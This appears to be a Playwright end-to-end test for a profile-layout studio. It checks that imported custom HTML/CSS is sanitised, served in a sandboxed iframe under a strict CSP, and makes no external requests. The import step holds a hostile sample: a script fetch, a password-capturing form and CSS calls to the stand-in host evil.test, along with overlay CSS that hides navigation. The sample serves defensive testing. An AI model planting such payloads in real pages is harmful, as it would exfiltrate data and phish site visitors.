import { expect, test, type Page } from "@playwright/test";

const MAILPIT_API = process.env.LOCAL_MAILPIT_API_URL ?? "http://127.0.0.1:8025";
const P4_PASS = "Phase4_Studio_Browser_E2E_Pass_2026!";

async function waitForMailpitMessage(
  recipientEmail: string,
  subjectMatch: RegExp,
  timeoutMs = 20_000,
): Promise<{ id: string; subject: string; text: string }> {
  const deadline = Date.now() + timeoutMs;
  while (Date.now() < deadline) {
    const listRes = await fetch(`${MAILPIT_API}/api/v1/messages?limit=50`);
    if (listRes.ok) {
      const list = (await listRes.json()) as {
        messages?: Array<{ ID: string; Subject: string; To: Array<{ Address: string }> }>;
      };
      const match = (list.messages ?? []).find(
        (m) =>
          m.To?.some((t) => t.Address.toLowerCase() === recipientEmail.toLowerCase()) &&
          subjectMatch.test(m.Subject),
      );
      if (match) {
        const msgRes = await fetch(`${MAILPIT_API}/api/v1/message/${match.ID}`);
        if (msgRes.ok) {
          const full = (await msgRes.json()) as { Text?: string; Subject?: string };
          return { id: match.ID, subject: full.Subject ?? match.Subject, text: full.Text ?? "" };
        }
      }
    }
    await new Promise((r) => setTimeout(r, 400));
  }
  throw new Error(`Timed out waiting for Mailpit message for ${recipientEmail}`);
}

async function registerAndLoginMember(
  page: Page,
  username: string,
  displayName: string,
  email: string,
) {
  await page.goto("/register");
  await page.fill("#reg-username", username);
  await page.fill("#reg-display-name", displayName);
  await page.fill("#reg-email", email);
  await page.fill("#reg-dob", "1995-04-12");
  await page.fill("#reg-password", P4_PASS);
  await page.getByLabel("Confirm Password").fill(P4_PASS);
  const checkboxes = page.locator('input[type="checkbox"]');
  const count = await checkboxes.count();
  for (let i = 0; i < count; i += 1) {
    await checkboxes.nth(i).check();
  }
  await page.getByRole("button", { name: /create account|register/i }).click();
  await expect(
    page.getByText(/check your email|verification email|account created/i).first(),
  ).toBeVisible();

  const msg = await waitForMailpitMessage(email, /verify|confirm/i);
  const match = msg.text.match(/https?:\/\/[^\s]+\/verify-email\?token=[^\s]+/);
  expect(match, `Missing verify link in ${msg.text}`).toBeTruthy();
  const verifyPath = new URL(match![0]).pathname + new URL(match![0]).search;

  await page.goto(verifyPath);
  await page.getByRole("button", { name: /confirm|verify/i }).click();
  await expect(page.getByText(/verified|sign in/i).first()).toBeVisible();

  await page.goto("/login");
  await page.fill('input[name="identifier"]', username);
  await page.fill('input[name="password"]', P4_PASS);
  await page.getByRole("button", { name: /sign in|log in/i }).click();
  await expect(page).toHaveURL(/\/account\/security/);
}

test.describe("Phase 4: Global Courier New Typography, Profile Studio & Adversarial Sandbox Containment", () => {
  test("verifies global Courier New typography, full Profile Studio workflow, real sandbox containment, Standard Profile toggle, SpaceHey import, and Reset to Default", async ({
    page,
  }) => {
    const suffix = Date.now().toString(36).slice(-5);
    const username = `p4_studio_${suffix}`;
    const email = `${username}@example.test`;

    // Track ALL network requests to guarantee zero external exfiltration from custom layouts
    const externalRequests: string[] = [];
    page.on("request", (req) => {
      try {
        const u = new URL(req.url());
        if (u.hostname !== "127.0.0.1" && u.hostname !== "localhost") {
          externalRequests.push(req.url());
        }
      } catch {
        // data:/about: URLs
      }
    });

    // 1. Verify Classic theme default Verdana/Tahoma/Arial typography on landing page
    await page.goto("/");
    const bodyFont = await page.evaluate(() => getComputedStyle(document.body).fontFamily);
    expect(bodyFont.toLowerCase()).toContain("verdana");

    // 2. Unauthenticated user visiting /profile/studio sees Sign In prompt & API denies 401
    await page.goto("/profile/studio");
    await expect(page.getByText(/sign in required/i)).toBeVisible();
    const unauthRes = await page.request.get("http://127.0.0.1:3001/v1/profile/studio/state");
    expect(unauthRes.status()).toBe(401);

    // 3. Register, verify, sign in & open /profile/edit
    await registerAndLoginMember(page, username, "Studio Creator", email);
    await page.goto("/profile/edit");

    // 4. Open Profile Studio from /profile/edit link
    await page.getByRole("link", { name: /open profile studio/i }).click();
    await expect(page).toHaveURL(/\/profile\/studio/);
    await expect(page.getByTestId("profile-studio-workspace")).toBeVisible();
    await expect(page.getByTestId("studio-preview-iframe")).toBeVisible();

    // Verify sandbox attribute & isolated origin on studio preview iframe
    const previewIframe = page.getByTestId("studio-preview-iframe");
    await expect(previewIframe).toHaveAttribute("sandbox", "");
    await expect(previewIframe).toHaveAttribute("referrerpolicy", "no-referrer");
    const previewSrc = await previewIframe.getAttribute("src");
    expect(previewSrc).toMatch(/^http:\/\/127\.0\.0\.1:3005\/render\/[A-Za-z0-9_-]+$/);

    // 5. Browse curated retro palettes & apply Neon Arcade palette
    await page.getByRole("button", { name: "Theme" }).click();
    await page.getByRole("button", { name: /browse 12 retro palettes/i }).click();
    const assetDialog = page.getByRole("dialog", { name: /retro asset library browser/i });
    await expect(assetDialog).toBeVisible();
    await assetDialog.getByPlaceholder(/Search 1,200\+ patterns/i).fill("Neon Arcade");
    const neonCard = assetDialog.locator('[data-asset-slug="pal_neon_arcade"]');
    await expect(neonCard).toBeVisible();
    await neonCard.getByRole("button", { name: "Apply" }).click();

    // 6. Switch to Split View & inject hostile HTML/CSS into CodeMirror 6 CSS editor
    await page.getByRole("button", { name: "Split View" }).click();
    await expect(page.getByTestId("codemirror-css")).toBeVisible();
    await page.getByRole("button", { name: "HTML Editor" }).click();
    await expect(page.getByTestId("codemirror-html")).toBeVisible();

    // Inject hostile payload via API sync/draft through CodeMirror by focusing editor or testing SpaceHey import + hostile CSS
    await page.getByRole("button", { name: /import \/ export/i }).click();
    const importDialog = page.getByRole("dialog", { name: /import and export layout/i });
    await expect(importDialog).toBeVisible();
    await importDialog.locator("textarea").first().fill(`
      <style>
        @import url("https://evil.test/exfil.css");
        body { background-color: #101422; color: #e2e8f0; }
        nav .links { display: none !important; }
        .ps-section { position: fixed; z-index: 999999; margin-top: -500px; background-image: url("https://evil.test/pixel.png"); border: 2px dashed #38bdf8; }
      </style>
      <div class="zine"><script>fetch("https://evil.test/steal")</script><form action="https://evil.test"><input type="password"></form><p>Retro SpaceHey Bio</p></div>
    `);
    await importDialog.getByRole("button", { name: /import & apply to draft/i }).click();
    await expect(importDialog.getByText(/external urls stripped/i)).toBeVisible();
    await importDialog.getByRole("button", { name: "Close" }).click();

    // 7. Save draft & Publish live through Phase 2 moderation
    await page.getByRole("button", { name: "Publish Layout" }).click();
    await expect(page.getByTestId("studio-notice")).toContainText(/published live as revision #1/i);

    // 8. Visit public /u/[username] and verify real browser-level adversarial containment!
    await page.goto(`/u/${username}`);
    await expect(page.getByTestId("host-layout-control-bar")).toBeVisible();
    const publicIframe = page.getByTestId("public-custom-layout-iframe");
    await expect(publicIframe).toBeVisible();
    await expect(publicIframe).toHaveAttribute("sandbox", "");
    await expect(publicIframe).toHaveAttribute("referrerpolicy", "no-referrer");
    const publicSrc = await publicIframe.getAttribute("src");
    expect(publicSrc).toMatch(/^http:\/\/127\.0\.0\.1:3005\/render\/[A-Za-z0-9_-]+$/);

    // Verify sandboxed iframe actually rendered sanitized content & stripped scripts/forms
    const iframeResponse = await page.request.get(publicSrc!);
    expect(iframeResponse.status()).toBe(200);
    const csp = iframeResponse.headers()["content-security-policy"] ?? "";
    expect(csp).toContain("script-src 'none'");
    expect(csp).toContain("connect-src 'none'");
    expect(csp).toContain("form-action 'none'");
    const iframeHtml = await iframeResponse.text();
    expect(iframeHtml).toContain("Retro SpaceHey Bio");
    expect(iframeHtml).not.toMatch(
      /<script|<form|evil\.test|position:\s*fixed|z-index:\s*999999|-500px/i,
    );

    // Verify host navigation & "View Standard Profile (Default Layout)" toggle remain visible & clickable
    const toggleBtn = page.getByTestId("toggle-standard-profile");
    await expect(toggleBtn).toBeVisible();
    await toggleBtn.click();
    await expect(page.getByTestId("public-custom-layout-iframe")).toHaveCount(0);
    await expect(page.getByText(/accessible courier new standard profile/i)).toBeVisible();
    await toggleBtn.click();
    await expect(page.getByTestId("public-custom-layout-iframe")).toBeVisible();

    // 9. Verify mobile viewport containment (375x812) — zero horizontal overflow, host controls clickable
    await page.setViewportSize({ width: 375, height: 812 });
    const hasOverflow = await page.evaluate(
      () => document.documentElement.scrollWidth > window.innerWidth + 2,
    );
    expect(hasOverflow).toBe(false);
    await expect(toggleBtn).toBeVisible();

    // 10. Verify Reset to Default preserves archive and restores Standard Profile cleanly
    await page.setViewportSize({ width: 1280, height: 800 });
    await page.goto("/profile/studio");
    await page.getByRole("button", { name: "Reset Default" }).click();
    await page.getByRole("button", { name: /confirm reset to default/i }).click();
    await expect(page.getByTestId("studio-notice")).toContainText(/custom layout deactivated/i);

    // Verify Version History still preserves Revision #1 after reset!
    await page.getByRole("button", { name: "History" }).click();
    await expect(page.getByRole("dialog", { name: /layout version history/i })).toContainText("#1");
    await page.getByRole("button", { name: "Close" }).click();

    await page.goto(`/u/${username}`);
    await expect(page.getByTestId("public-custom-layout-iframe")).toHaveCount(0);

    // 11. Zero external network requests during the entire test run!
    expect(externalRequests).toEqual([]);
  });
});
